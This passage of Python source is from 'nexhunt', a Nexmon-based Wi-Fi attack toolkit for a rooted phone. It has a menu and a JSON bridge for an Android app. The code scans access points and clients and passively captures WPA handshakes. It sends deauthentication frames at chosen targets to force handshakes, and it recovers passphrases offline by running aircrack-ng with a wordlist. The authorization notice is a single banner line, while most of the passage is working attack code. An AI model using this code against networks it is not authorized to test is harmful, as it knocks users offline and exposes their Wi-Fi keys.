                        on_event({"event": "handshake", "bssid": b, "ssid": ssid,
                                  "path": out})
            if not on_event:
                print("\r    ch%d | %ds | %d handshakes | %d APs seen   "
                      % (channel, int(time.time() - start), len(saved), len(ssids)),
                      end="", flush=True)
    except KeyboardInterrupt:
        if not on_event:          # redundant with _json_passive's passive_complete event
            print("\n[*] stopping passive capture (%d handshakes)" % len(saved))
    finally:
        _stop_proc(proc)
        shutil.rmtree(scratch, ignore_errors=True)
    return saved


def management_capture(channel, duration=60):
    """Passively save a channel capture and summarize disassociation events.

    This is deliberately receive-only. It preserves the converted pcap so a
    field session can be reviewed later instead of reducing the run to a
    handshake count and deleting the raw evidence.
    """
    if not channel_supported(channel):
        raise ValueError("channel must be 1-14 (2.4GHz)")
    if duration < 1:
        raise ValueError("duration must be at least 1 second")
    os.makedirs(FIELD_CAPTURE_DIR, exist_ok=True)
    scratch = tempfile.mkdtemp(prefix="nexhunt_mgmt_")
    raw = os.path.join(scratch, "field.pcap")
    converted = os.path.join(scratch, "field_rt.pcap")
    proc = None
    try:
        ensure_monitor(channel)
        proc = subprocess.Popen(
            ["tcpdump", "-i", DEFAULT_IFACE, "-U", "-Z", "root", "-w", raw],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        deadline = time.time() + duration
        while time.time() < deadline:
            time.sleep(min(1, max(0, deadline - time.time())))
        _stop_proc(proc)
        proc = None
        if not _pcap_ready(raw):
            return None
        convert(raw, converted)
        out = os.path.join(
            FIELD_CAPTURE_DIR,
            "management_ch%d_%s.pcap" % (channel, time.strftime("%Y%m%d-%H%M%S")),
        )
        shutil.copyfile(converted, out)
        rows = _tshark(
            out,
            "wlan.fc.type==0 && (wlan.fc.subtype==10 || wlan.fc.subtype==12)",
            ["-e", "wlan.fc.subtype", "-e", "wlan.sa", "-e", "wlan.da", "-e", "wlan.bssid"],
        )
        disassoc = sum(1 for row in rows if row.split("\t", 1)[0] == "10")
        deauth = sum(1 for row in rows if row.split("\t", 1)[0] == "12")
        return {"path": out, "frames": len(rows), "disassoc": disassoc, "deauth": deauth}
    finally:
        _stop_proc(proc)
        shutil.rmtree(scratch, ignore_errors=True)


# --------------------------------------------------------------------------
# crack: aircrack-ng (device I/O)
# --------------------------------------------------------------------------

def crack(pcap, wordlist, output_sink=None):
    """Run aircrack-ng against pcap+wordlist. Returns the key if found, else
    None. Streams aircrack output to the terminal."""
    if not os.path.exists(pcap):
        print("[!] no such capture: %s" % pcap)
        return None
    if not os.path.exists(wordlist):
        print("[!] no such wordlist: %s" % wordlist)
        return None
    proc = subprocess.Popen(["aircrack-ng", pcap, "-w", wordlist],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    key = None
    for raw in proc.stdout:
        line = raw.decode("utf-8", "replace")
        if output_sink:
            output_sink({"event": "crack_output", "text": line})
        else:
            print(line, end="")
        if "KEY FOUND" in line:
            start = line.find("[")
            end = line.find("]")
            if start != -1 and end != -1:
                key = line[start + 1:end].strip()
    proc.wait()
    return key


# --------------------------------------------------------------------------
# preflight + safety
# --------------------------------------------------------------------------

def _free_mb(path):
    """Free megabytes on the filesystem holding `path`."""
    st = os.statvfs(path)
    return st.f_bavail * st.f_frsize // (1024 * 1024)


def _dir_writable(path):
    """True if we can create the dir and write+remove a probe file in it."""
    try:
        os.makedirs(path, exist_ok=True)
        probe = os.path.join(path, ".nexhunt_write_test")
        with open(probe, "w") as f:
            f.write("x")
        os.remove(probe)
        return True
    except OSError:
        return False


def _check_monitor_roundtrip():
    """Enable monitor, read it back, disable. True only if read-back was 2."""
    try:
        monitor_on()
        ok = monitor_state() == "2"
    except NexhuntError:
        ok = False
    finally:
        monitor_off()
    return ok


def preflight(check_monitor=True):
    """Return list of problems; empty means good to go. Checks not just that
    tools are present but that they actually execute, that the interface and
    property services exist, that the capture dir is writable with disk to
    spare, and (unless check_monitor is False) that a monitor enable/read/
    disable round-trip works. Pass check_monitor=False to skip radio mutation
    (tests, selftest)."""
    problems = []
    if os.geteuid() != 0:
        problems.append("must run as root")
    if not os.path.exists("/sys/class/net/" + DEFAULT_IFACE):
        problems.append("interface %s not present" % DEFAULT_IFACE)
    if not os.path.exists(NEXUTIL):
        problems.append("nexutil not found at %s (is /system mounted?)" % NEXUTIL)
    else:
        rc, _o = run([NEXUTIL, "-V"])
        if rc == 127:
            problems.append("nexutil will not execute")
    if not os.path.exists(SETPROP):
        problems.append("setprop not found at %s" % SETPROP)
    for t in REQUIRED_TOOLS:
        if shutil.which(t) is None:
            problems.append("missing tool: %s" % t)
        else:
            rc, _o = run([t, *TOOL_PROBE.get(t, ["--version"])])
            if rc == 127:
                problems.append("tool will not execute: %s" % t)
    if not _dir_writable(HANDSHAKE_DIR):
        problems.append("capture dir not writable: %s" % HANDSHAKE_DIR)
    else:
        free_mb = _free_mb(HANDSHAKE_DIR)
        if free_mb < 50:
            problems.append("low disk: %d MB free" % free_mb)
    if check_monitor and not _check_monitor_roundtrip():
        problems.append("monitor mode round-trip failed")
    return problems


def storage_ok():
    return os.path.isdir("/sdcard/DCIM")


def on_exit():
    print("\n[*] restoring wifi...")
    restore_wifi()
    if not storage_ok():
        print("[!] storage FUSE down. Fix: setprop ctl.restart vold")


ANSI = {
    "reset": "\033[0m",
    "bold": "\033[1m",
    "dim": "\033[2m",
    "red": "\033[31m",
    "green": "\033[32m",
    "yellow": "\033[33m",
    "blue": "\033[34m",
    "magenta": "\033[35m",
    "cyan": "\033[36m",
    "white": "\033[37m",
}


def colors_enabled(stream=None):
    """Use color only when the terminal can reasonably display ANSI codes."""
    override = os.environ.get("NEXHUNT_COLOR", "").lower()
    if override in ("0", "no", "false", "off") or "NO_COLOR" in os.environ:
        return False
    if override in ("1", "yes", "true", "on"):
        return True
    stream = stream or sys.stdout
    return bool(getattr(stream, "isatty", lambda: False)())


def ui(text, color=None, *, bold=False, dim=False):
    """Style human TUI text while leaving pipes, logs, and JSON untouched."""
    if not colors_enabled() or not (color or bold or dim):
        return text
    codes = []
    if bold:
        codes.append(ANSI["bold"])
    if dim:
        codes.append(ANSI["dim"])
    if color:
        codes.append(ANSI[color])
    return "".join(codes) + text + ANSI["reset"]


def banner():
    print(ui("+------------------------------------------------+", "cyan", bold=True))
    print(ui("|  N E X H U N T   //   L I N U X  F I E L D    |", "cyan", bold=True))
    print(ui("|  Nexmon Wi-Fi toolkit  -  wlan0 / BCM4339     |", "magenta"))
    print(ui("+------------------------------------------------+", "cyan", bold=True))
    print(ui("  authorized networks only · passive-first", "yellow", dim=True))


# --------------------------------------------------------------------------
# ui: menus
# --------------------------------------------------------------------------

def _menu(title, options):
    """options: list of (label, callable). Loops until Back (0)."""
    while True:
        print("\n" + ui("-- %s --" % title, "blue", bold=True))
        for i, (label, _fn) in enumerate(options, 1):
            print(ui("  %d) " % i, "cyan", bold=True) + label)
        print(ui("  0) Back", "dim"))
        choice = input(ui("> ", "green", bold=True)).strip()
        if choice == "0":
            return
        try:
            idx = int(choice) - 1
        except (ValueError, IndexError):
            print(ui("[!] pick a number from the list", "red"))
            continue
        if 0 <= idx < len(options):
            try:
                options[idx][1]()
            except NexhuntError as e:
                # A must-succeed command failed; log it, tell the user, and
                # keep the app alive so wifi still gets restored on exit.
                log_event("menu", "error", str(e))
                print(ui("[!] %s" % e, "red"))
        else:
            print(ui("[!] pick a number from the list", "red"))


class Session:
    def __init__(self):
        self.aps = {}
        self.clients = {}

    def do_scan(self):
        monitor_on()
        print("[*] scanning ch 1-11 ...")
        self.aps, self.clients = scan()
        snapshot_path = write_scan_snapshot(self.aps, self.clients)
        log_event("scan", "ok")
        print("[+] %d APs, %d with clients" % (len(self.aps), len(self.clients)))
        self.show_scan()
        print("[+] scan snapshot: %s" % snapshot_path)

    def show_scan(self):
        if not self.aps:
            print("[!] no networks observed in the last scan")
            return
        print("\n  #  SSID                  CH  PWR  ENC   CLIENTS  BSSID")
        for i, a in enumerate(self._ap_list(), 1):
            print("  %-2d %-20s %3d %4d  %-5s %5d    %s" % (
                i, a["ssid"][:20], a["channel"], a["signal"], a["enc"],
                len(self.clients.get(a["bssid"], set())), a["bssid"]))

    def do_field_check(self):
        print("[*] running field preflight")
        problems = preflight()
        info = _device_info()
        print("device: %s" % info.get("model", "unknown"))
        print("firmware: %s" % info.get("firmware", "unknown"))
        print("interface: %s" % DEFAULT_IFACE)
        print("monitor: %s" % monitor_state())
        print("captures: %s" % FIELD_CAPTURE_DIR)
        print("handshakes: %s" % HANDSHAKE_DIR)
        if problems:
            print("[!] preflight failed:")
            for problem in problems:
                print("  - %s" % problem)
        else:
            print("[+] preflight OK")

    def do_management_capture(self):
        print("Passive management capture records packets only; it does not transmit.")
        sel = input("channel (1-14)> ").strip()
        try:
            channel = int(sel)
            duration = int(input("duration seconds [60]> ").strip() or "60")
            result = management_capture(channel, duration)
        except (ValueError, NexhuntError) as error:
            print("[!] %s" % error)
            return
        if not result:
            print("[!] no packets captured")
            return
        log_event("management_capture", "ok", channel=channel,
                  path=result["path"], disassoc=result["disassoc"],
                  deauth=result["deauth"])
        print("[+] saved: %s" % result["path"])
        print("[+] management frames: %d" % result["frames"])
        print("[+] disassociation: %d" % result["disassoc"])
        print("[+] deauthentication: %d" % result["deauth"])

    def do_discovery_menu(self):
        _menu("discovery", [
            ("Scan networks            - channels, signal, clients", self.do_scan),
            ("Show last scan           - render the saved results", self.show_scan),
            ("Management capture       - passive disassoc/deauth watch", self.do_management_capture),
        ])

    def do_passive(self):
        """Park on a channel and passively grab handshakes from every AP on it."""
        rows = self._ap_list()
        if rows:
            print("\nNetworks discovered in the last scan:")
            print("  #  SSID                  CHANNEL  SIGNAL  BSSID")
            for i, ap in enumerate(rows, 1):
                print("  %-2d %-20s %7d  %6d  %s" % (
                    i, ap["ssid"][:20], ap["channel"], ap["signal"], ap["bssid"]))
            print("  0) Enter a channel manually")
            choice = input("select network/channel> ").strip()
            if choice != "0":
                try:
                    channel = rows[int(choice) - 1]["channel"]
                except (ValueError, IndexError):
                    print("[!] invalid network selection")
                    return
                print("[*] selected channel %d for %s" %
                      (channel, rows[int(choice) - 1]["ssid"]))
                saved = passive_capture(channel)
                print("[+] passive session complete: %d handshakes" % len(saved))
                return
        sel = input("channel to park on (1-14)> ").strip()
        try:
            channel = int(sel)
        except ValueError:
            print("[!] enter a channel number 1-14")
            return
        if not channel_supported(channel):
            print("[!] channel must be 1-14 (2.4GHz)")
            return
        saved = passive_capture(channel)
        print("[+] passive session complete: %d handshakes" % len(saved))

    def do_captures(self):
        os.makedirs(HANDSHAKE_DIR, exist_ok=True)
        os.makedirs(FIELD_CAPTURE_DIR, exist_ok=True)
        rows = []
        for directory in (HANDSHAKE_DIR, FIELD_CAPTURE_DIR):
            for name in sorted(os.listdir(directory)):
                path = os.path.join(directory, name)
                if name.endswith(".pcap") and os.path.isfile(path):
                    rows.append((directory, _capture_metadata(path)))
        if not rows:
            print("[!] no captures found")
            return
        print("\n  #  TYPE          FILE                                      SIZE  STATUS")
        for i, (directory, row) in enumerate(rows, 1):
            kind = "handshake" if directory == HANDSHAKE_DIR else "management"
            status = "complete" if row.get("complete") else "observed"
            print("  %-2d %-12s %-40s %6d  %s" % (
                i, kind, row["name"][:40], row["size"], status))
        print("\nUse the Reports menu to export the last scan.")

    def do_evidence_menu(self):
        _menu("evidence", [
            ("View captures            - files, sizes, handshake status", self.do_captures),
            ("Export reports           - JSON or Markdown scan report", self.do_reports),
            ("Crack a handshake        - offline wordlist test", self.do_crack),
        ])

    def do_reports(self):
        source = os.path.join(REPORT_DIR, "latest-scan.json")
        if not os.path.exists(source):
            print("[!] run a scan before exporting a report")
            return
        print("1) JSON report\n2) Markdown report\n0) Back")
        choice = input("> ").strip()
        if choice not in ("1", "2"):
            return
        fmt = "json" if choice == "1" else "markdown"
        path = write_report(fmt)
        print("[+] report written: %s" % path)

    def do_status(self):
        print("device: %s" % _device_info().get("model", "unknown"))
        print("firmware: %s" % _device_info().get("firmware", "unknown"))
        print("monitor: %s" % monitor_state())
        print("channel: %s" % _nex("-k")[1].strip())
        print("log: %s" % _log_location_hint())

    def do_restore(self):
        print("[*] restoring Wi-Fi")
        result = restore_wifi()
        print("restore states: %s" % " -> ".join(result["states"]))
        if result["failure_reason"]:
            print("restore note: %s" % result["failure_reason"])

    def do_system_menu(self):
        _menu("system", [
            ("Field check              - device, tools, monitor, storage", self.do_field_check),
            ("Radio/status             - monitor, channel, firmware, log", self.do_status),
            ("Restore Wi-Fi            - return to managed mode", self.do_restore),
        ])

    def _ap_list(self):
        return sorted(self.aps.values(), key=lambda a: a["signal"], reverse=True)

    def do_targets(self):
        if not self.aps:
            print("[!] run a scan first")
            return
        rows = self._ap_list()
        print("\n  #  SSID                  CH  PWR  ENC")
        for i, a in enumerate(rows, 1):
            print("  %-2d %-20s %3d %4d  %s"
                  % (i, a["ssid"][:20], a["channel"], a["signal"], a["enc"]))
        sel = input("target #> ").strip()
        try:
            ap = rows[int(sel) - 1]
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        self._target_menu(ap)

    def _clients_of(self, ap):
        return sorted(self.clients.get(ap["bssid"], set()))

    def _pick_client(self, ap):
        cs = self._clients_of(ap)
        if not cs:
            return None
        print("  0) all clients (broadcast)")
        for i, c in enumerate(cs, 1):
            print("  %d) %s" % (i, c))
        sel = input("client #> ").strip()
        if sel == "0" or not sel:
            return None
        try:
            return cs[int(sel) - 1]
        except (ValueError, IndexError):
            return None

    def _target_menu(self, ap):
        def cap():
            cl = self._pick_client(ap)
            monitor_on()
            path = capture_handshake(ap, cl or BROADCAST)
            log_event("capture", "ok" if path else "none",
                      channel=ap["channel"], path=path)
            print("[+] saved %s" % path if path else "[!] no handshake, retry")

        def deauth_action():
            cl = self._pick_client(ap)
            tgt = cl or BROADCAST
            print("Deauth %s / client %s" % (ap["ssid"], tgt))
            if input("confirm (y/N)> ").strip().lower() != "y":
                return
            monitor_on()
            n = deauth(ap["bssid"], tgt, count=128)
            log_event("deauth", "ok", channel=ap["channel"])
            print("[+] sent %d deauth frames" % n)

        def show_clients():
            cs = self._clients_of(ap)
            print("clients:", ", ".join(cs) if cs else "(none seen)")

        _menu("%s  %s  ch%d" % (ap["ssid"], ap["bssid"], ap["channel"]),
              [("Capture handshake", cap),
               ("Deauth", deauth_action),
               ("Show clients", show_clients)])

    def do_crack(self):
        os.makedirs(HANDSHAKE_DIR, exist_ok=True)
        try:
            entries = os.listdir(HANDSHAKE_DIR)
        except OSError:
            entries = []
        pcaps = [f for f in entries if f.endswith(".pcap")]
        if not pcaps:
            print("[!] no captures in %s" % HANDSHAKE_DIR)
            return
        for i, f in enumerate(pcaps, 1):
            print("  %d) %s" % (i, f))
        sel = input("capture #> ").strip()
        try:
            pcap = os.path.join(HANDSHAKE_DIR, pcaps[int(sel) - 1])
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        wl = input("wordlist path> ").strip()
        key = crack(pcap, wl)
        log_event("crack", "ok" if key else "none", path=pcap)
        print("[+] KEY: %s" % key if key else "[!] not found")


def _ensure_kali_path():
    """Prepend the standard Kali bin dirs to PATH if missing. A bare `chroot`
    (how the Android app launches the backend) inherits Android's PATH, which
    omits /usr/bin etc., so shutil.which()/subprocess would not find tshark,
    tcpdump, editcap or aircrack-ng even though they are installed. Idempotent."""
    parts = os.environ.get("PATH", "").split(os.pathsep)
    missing = [d for d in KALI_PATH_DIRS if d not in parts]
    if missing:
        os.environ["PATH"] = os.pathsep.join(
            missing + [p for p in parts if p])


def main():
    _ensure_kali_path()       # find Kali tools even under a bare chroot
    _apply_phone_timezone()   # log timestamps in the phone's local time
    problems = preflight()
    if problems:
        print("Preflight failed:")
        for p in problems:
            print("  - %s" % p)
        sys.exit(1)
    banner()
    atexit.register(on_exit)
    s = Session()
    _menu("main", [
        ("System                   - field check, radio, restore", s.do_system_menu),
        ("Discovery                - scan, results, management watch", s.do_discovery_menu),
        ("Passive handshake        - park on a channel, receive only", s.do_passive),
        ("Evidence                 - captures, reports, offline crack", s.do_evidence_menu),
        ("Targeted testing         - authorized capture/deauth tools", s.do_targets),
    ])


def _log_location_hint():
    """Human hint about where the log was written, preferring the phone-visible
    copy on Internal storage when it exists."""
    if os.path.exists(PUBLIC_LOG_FILE):
        return "Files app > Internal storage > nethunter > nexhunt-log.txt " \
            "(tap to open; %s)" % PUBLIC_LOG_FILE
    return "%s  (inside the chroot; not visible to the Files app)" % LOG_FILE


def selftest():
    """--selftest: quick on-device checks. Restores wifi at the end. The
    monitor round-trip is exercised explicitly below, so preflight skips it."""
    _apply_phone_timezone()   # log timestamps in the phone's local time
    print("preflight:", preflight(check_monitor=False) or "OK")
    monitor_on()
    print("monitor:", monitor_state())
    monitor_off()
    print("[*] restoring wifi")
    result = restore_wifi()
    print("restore states:", " -> ".join(result["states"]))
    if result["failure_reason"]:
        print("restore note:", result["failure_reason"])
    print("log:", _log_location_hint())


def _json_emit(payload):
    """Write one newline-delimited JSON event for the Android bridge."""
    print(json.dumps(payload, sort_keys=True, default=str), flush=True)


def _json_check(name, ok, detail=""):
    event = {"event": "check", "name": name,
             "status": "ok" if ok else "error"}
    if detail:
        event["detail"] = detail
    _json_emit(event)
    return ok


def _json_preflight():
    """Non-destructive checks suitable for the Android home screen."""
    _json_emit({"event": "preflight_started"})
    checks = []
    checks.append(_json_check("root", os.geteuid() == 0,
                             "run through su as root"))
    iface_ok = os.path.exists("/sys/class/net/" + DEFAULT_IFACE)
    checks.append(_json_check("interface", iface_ok, DEFAULT_IFACE))
    nex_ok = os.path.exists(NEXUTIL)
    checks.append(_json_check("nexutil", nex_ok, NEXUTIL))
    checks.append(_json_check("python", bool(sys.executable)))
    for tool in REQUIRED_TOOLS:
        tool_path = shutil.which(tool)
        checks.append(_json_check(tool, tool_path is not None,
                                  tool_path or "install in the Kali chroot"))
    capture_ok = _dir_writable(HANDSHAKE_DIR)
    reports_ok = _dir_writable(REPORT_DIR)
    checks.append(_json_check("capture_storage", capture_ok, HANDSHAKE_DIR))
    checks.append(_json_check("report_storage", reports_ok, REPORT_DIR))
    info = _device_info()
    _json_emit({"event": "device_info", "model": info.get("model"),
                "firmware": info.get("firmware"), "interface": DEFAULT_IFACE,
                "supported_chipset": "BCM4339 / Nexus 5"})
    _json_emit({"event": "preflight_complete", "ok": all(checks)})
    return 0 if all(checks) else 1


def _json_selftest():
    """Run the monitor round-trip with structured output and cleanup."""
    if _json_preflight() != 0:
        return 1
    try:
        monitor_on()
        _json_emit({"event": "monitor_check", "status": monitor_state()})
        return 0
    except (NexhuntError, OSError) as error:
        _json_emit({"event": "error", "code": "monitor_check_failed",
                    "message": str(error)})
        return 1
    finally:
        _json_cleanup()


def _json_scan(channels, dwell):
    channels = [int(ch) for ch in channels]
    _json_emit({"event": "scan_started", "channels": channels,
                "dwell_seconds": dwell})
    aps, clients = scan(channels=channels, dwell=dwell, event_sink=_json_emit)
    ap_rows = sorted(aps.values(), key=lambda row: row["signal"], reverse=True)
    client_rows = {bssid: sorted(values) for bssid, values in clients.items()}
    snapshot_path = write_scan_snapshot(aps, clients, channels=channels, dwell=dwell)
    _json_emit({"event": "scan_result", "aps": ap_rows, "clients": client_rows,
                "snapshot": snapshot_path})
    return 0


def _capture_metadata(path):
    stat = os.stat(path)
    digest = hashlib.sha256()
    with open(path, "rb") as handle:
        for block in iter(lambda: handle.read(1024 * 1024), b""):
            digest.update(block)
    msgnrs = set()
    try:
        lines = _tshark(path, "eapol",
                        ["-e", "wlan.bssid", "-e",
                         "wlan_rsna_eapol.keydes.msgnr"])
        for values in parse_eapol_msgnrs(lines).values():
            msgnrs.update(values)
    except (NexhuntError, OSError):
        pass
    return {
        "name": os.path.basename(path),
        "path": path,
        "size": stat.st_size,
        "modified": stat.st_mtime,
        "sha256": digest.hexdigest(),
        "messages": sorted(msgnrs),
        "complete": eapol_complete(msgnrs),
    }


def _json_captures():
    os.makedirs(HANDSHAKE_DIR, exist_ok=True)
    rows = []
    for name in sorted(os.listdir(HANDSHAKE_DIR)):
        path = os.path.join(HANDSHAKE_DIR, name)
        if name.endswith(".pcap") and os.path.isfile(path):
            rows.append(_capture_metadata(path))
    _json_emit({"event": "captures", "captures": rows})
    return 0


def _report_markdown(snapshot):
    lines = ["# Nexhunt Wi-Fi Assessment", "",
             "Generated: %s" % time.strftime("%Y-%m-%d %H:%M:%S",
                                               time.localtime(snapshot["generated_at"])),
             "", "## Device", "",
             "- Model: %s" % snapshot["device"].get("model", "unknown"),
             "- Firmware: %s" % snapshot["device"].get("firmware", "unknown"),
             "", "## Access points", "",
             "| SSID | BSSID | Channel | Signal | Encryption |",
             "|---|---|---:|---:|---|"]
    for ap in snapshot.get("aps", []):
        lines.append("| %s | %s | %s | %s | %s |" %
                     (ap.get("ssid", ""), ap.get("bssid", ""),
                      ap.get("channel", ""), ap.get("signal", ""),
                      ap.get("enc", "")))
    lines += ["", "## Observed clients", ""]
    for bssid, clients in snapshot.get("clients", {}).items():
        lines.append("- `%s`: %s" % (bssid, ", ".join(clients) or "none"))
    lines += ["", "## Evidence status", "",
              "This report contains observations from the selected scan "
              "window. It does not prove ownership, authorization, or device "
              "presence outside that window."]
    return "\n".join(lines) + "\n"


def write_scan_snapshot(aps, clients, channels=None, dwell=3):
    """Persist the latest scan for both the TUI and Android report flows."""
    os.makedirs(REPORT_DIR, exist_ok=True)
    snapshot = {
        "schema": 1,
        "generated_at": time.time(),
        "device": _device_info(),
        "channels": list(channels) if channels is not None else list(range(1, 12)),
        "dwell_seconds": dwell,
        "aps": sorted(aps.values(), key=lambda row: row["signal"], reverse=True),
        "clients": {bssid: sorted(values) for bssid, values in clients.items()},
    }
    path = os.path.join(REPORT_DIR, "latest-scan.json")
    with open(path, "w") as handle:
        json.dump(snapshot, handle, indent=2, sort_keys=True)
        handle.write("\n")
    return path


def write_report(fmt="json"):
    """Write a report from the persisted latest scan and return its path."""
    source = os.path.join(REPORT_DIR, "latest-scan.json")
    if not os.path.exists(source):
        raise NexhuntError(["report"], 1, "run a scan before exporting a report")
    with open(source) as handle:
        snapshot = json.load(handle)
    os.makedirs(REPORT_DIR, exist_ok=True)
    extension = "json" if fmt == "json" else "md"
    path = os.path.join(REPORT_DIR, "nexhunt-report.%s" % extension)
    content = (json.dumps(snapshot, indent=2, sort_keys=True) + "\n"
               if fmt == "json" else _report_markdown(snapshot))
    with open(path, "w") as handle:
        handle.write(content)
    return path


def _json_report(fmt):
    source = os.path.join(REPORT_DIR, "latest-scan.json")
    if not os.path.exists(source):
        _json_emit({"event": "error", "code": "no_scan",
                    "message": "run a scan before exporting a report"})
        return 1
    path = write_report(fmt)
    _json_emit({"event": "report_complete", "format": fmt, "path": path,
                    "bytes": os.path.getsize(path)})
    return 0


def _json_cleanup():
    """Restore radio state without contaminating the JSON event stream."""
    try:
        result = restore_wifi(verbose=False, record=False)
        _json_emit({"event": "restore_complete", **result,
                    "connected": result["ok"]})
    except Exception as error:
        _json_emit({"event": "error", "code": "restore_failed",
                    "message": str(error)})


def _sigterm_stops_passive(_signum, _frame):
    """SIGTERM -> KeyboardInterrupt so the Android app can stop a streaming passive
    session cleanly (the KeyboardInterrupt unwinds passive_capture and its restore
    runs). The app sends SIGTERM via `pkill -TERM -f 'nexhunt --json passive'`."""
    raise KeyboardInterrupt


def _json_passive(channel, poll=4):
    """Streaming passive capture for the JSON bridge: park on `channel`, emit a
    handshake event per network and a periodic tick, and restore Wi-Fi exactly
    once on stop (in finally, so restore_complete is streamed before we exit)."""
    _json_emit({"event": "passive_started", "channel": channel,
                "poll_seconds": poll})
    saved = {}
    try:
        saved = passive_capture(channel, poll=poll, on_event=_json_emit)
    finally:
        signal.signal(signal.SIGTERM, signal.SIG_DFL)   # a 2nd signal must not abort restore
        _json_emit({"event": "passive_complete", "handshakes": len(saved)})
        _json_cleanup()
    return 0


def _json_parser():
    parser = argparse.ArgumentParser(prog="nexhunt --json")
    sub = parser.add_subparsers(dest="command", required=True)
    sub.add_parser("preflight")
    sub.add_parser("selftest")
    scan_parser = sub.add_parser("scan")
    scan_parser.add_argument("--dwell", type=int, default=3)
    scan_parser.add_argument("--channels", nargs="+", type=int,
                             default=list(range(1, 12)))
    sub.add_parser("targets")
    client_parser = sub.add_parser("clients")
    client_parser.add_argument("--bssid")
    capture_parser = sub.add_parser("capture")
    capture_parser.add_argument("--bssid", required=True)
    capture_parser.add_argument("--ssid", default="hidden")
    capture_parser.add_argument("--channel", required=True, type=int)
    capture_parser.add_argument("--client", default=BROADCAST)
    capture_parser.add_argument("--timeout", type=int, default=60)
    capture_parser.add_argument("--burst", type=int, default=30)
    deauth_parser = sub.add_parser("deauth")
    deauth_parser.add_argument("--bssid", required=True)
    deauth_parser.add_argument("--channel", required=True, type=int)
    deauth_parser.add_argument("--client", default=BROADCAST)
    deauth_parser.add_argument("--count", type=int, default=128)
    passive_parser = sub.add_parser("passive")
    passive_parser.add_argument("--channel", required=True, type=int)
    passive_parser.add_argument("--poll", type=int, default=4)
    sub.add_parser("captures")
    crack_parser = sub.add_parser("crack")
    crack_parser.add_argument("--pcap", required=True)
    crack_parser.add_argument("--wordlist", required=True)
    report_parser = sub.add_parser("report")
    report_parser.add_argument("--format", choices=("json", "markdown"),
                               default="json")
    sub.add_parser("restore")
    return parser


def json_mode(argv):
    """Dispatch the stable, line-oriented bridge used by the APK."""
    _ensure_kali_path()       # the app launches us via a bare chroot -> fix PATH
    args = _json_parser().parse_args(argv)
    if args.command in ("scan", "targets", "clients", "capture", "deauth"):
        atexit.register(_json_cleanup)          # these mutate the radio -> restore on exit
    try:
        if args.command == "preflight":
            return _json_preflight()
        if args.command == "selftest":
            return _json_selftest()
        if args.command == "passive":
            signal.signal(signal.SIGTERM, _sigterm_stops_passive)
            return _json_passive(args.channel, args.poll)
        if args.command == "scan":
            return _json_scan(args.channels, args.dwell)   # honor --channels/--dwell
        if args.command in ("targets", "clients"):
            return _json_scan(list(range(1, 12)), 3)
        if args.command == "capture":
            ap = {"bssid": args.bssid, "ssid": args.ssid,
                  "channel": args.channel}
            _json_emit({"event": "capture_started", "bssid": args.bssid,
                        "channel": args.channel})
            path = capture_handshake(ap, args.client, args.timeout, args.burst)
            _json_emit({"event": "capture_complete", "path": path,
                        "complete": bool(path)})
            return 0 if path else 2
        if args.command == "deauth":
            ensure_monitor(args.channel)
            sent = deauth(args.bssid, args.client, args.count)
            _json_emit({"event": "deauth_complete", "bssid": args.bssid,
                        "client": args.client, "sent": sent})
            return 0
        if args.command == "captures":
            return _json_captures()
        if args.command == "crack":
            _json_emit({"event": "crack_started", "pcap": args.pcap})
            key = crack(args.pcap, args.wordlist, output_sink=_json_emit)
            _json_emit({"event": "crack_complete", "found": bool(key),
                        "key": key})
            return 0 if key else 2
        if args.command == "report":
            return _json_report(args.format)
        if args.command == "restore":
            result = restore_wifi(verbose=False)
            _json_emit({"event": "restore_complete", **result,
                        "connected": result["ok"]})
            return 0 if result["ok"] else 2
    except (NexhuntError, OSError, ValueError) as error:
        _json_emit({"event": "error", "code": "operation_failed",
                    "message": str(error)})
        return 1
    return 1


VERSION = "1.0.0"

USAGE = """nexhunt %s - Nexmon-native Wi-Fi toolkit (BCM4339 / Nexus 5)

Usage:
  python3 nexhunt                       interactive menu
  python3 nexhunt passive <channel>     park on a 2.4GHz channel, grab handshakes
                                        from every AP on it (no transmit; Ctrl-C
                                        to stop). The recommended mode.
  python3 nexhunt scan                  list networks + their channels
  python3 nexhunt active <ch> <bssid> [client]
                                        deauth a target to force its handshake
  python3 nexhunt crack <pcap> [wordlist]
                                        recover a passphrase from a capture
  python3 nexhunt --selftest            quick on-device checks, then restore
  python3 nexhunt --json COMMAND        JSON bridge for the Nexhunt Android app
  python3 nexhunt --version | --help

Multi-phone rig: run 'nexhunt passive N' on each phone with a different channel
(e.g. 1, 6, 11) to cover the band in parallel.

Run as root, inside the Kali NetHunter chroot.
For networks you OWN or are authorized to test. See SECURITY.md.
Docs: https://github.com/dkyazzentwatwa/nexhunt
""" % VERSION


def _cli_channel(args):
    """Parse a channel from CLI args, or prompt. Returns int or None (invalid)."""
    raw = args[0] if args else input("channel to park on (1-14)> ").strip()
    try:
        ch = int(raw)
    except ValueError:
        print("[!] channel must be a number 1-14"); return None
    if not channel_supported(ch):
        print("[!] channel must be 1-14 (2.4GHz)"); return None
    return ch


def cli_passive(args):
    """`nexhunt passive <channel>` — park and passively capture until Ctrl-C."""
    _apply_phone_timezone()
    ch = _cli_channel(args)
    if ch is None:
        return 2
    atexit.register(on_exit)                # restore Wi-Fi when we exit
    passive_capture(ch)
    return 0


def cli_scan(args):
    """`nexhunt scan` — scan 2.4GHz and print a table of networks."""
    _apply_phone_timezone()
    atexit.register(on_exit)
    aps, clients = scan()
    rows = sorted(aps.values(), key=lambda a: a["signal"], reverse=True)
    print("\n  SSID                  CH  PWR  ENC   CLIENTS  BSSID")
    for a in rows:
        n = len(clients.get(a["bssid"], set()))
        print("  %-20s %3d %4d  %-5s %5d    %s"
              % (a["ssid"][:20], a["channel"], a["signal"], a["enc"], n, a["bssid"]))
    print("\n%d APs on 2.4GHz. Park a phone on a busy channel: nexhunt passive <ch>"
          % len(aps))
    return 0


def cli_active(args):
    """`nexhunt active <channel> <bssid> [client]` — deauth-forced capture."""
    _apply_phone_timezone()
    if len(args) < 2:
        print("usage: nexhunt active <channel> <bssid> [client-mac]"); return 2
    ch = _cli_channel(args[:1])
    if ch is None:
        return 2
    atexit.register(on_exit)
    ap = {"bssid": args[1], "channel": ch, "ssid": args[1]}
    path = capture_handshake(ap, args[2] if len(args) > 2 else BROADCAST)
    print("[+] saved %s" % path if path else "[!] no handshake captured")
    return 0 if path else 1


def cli_crack(args):
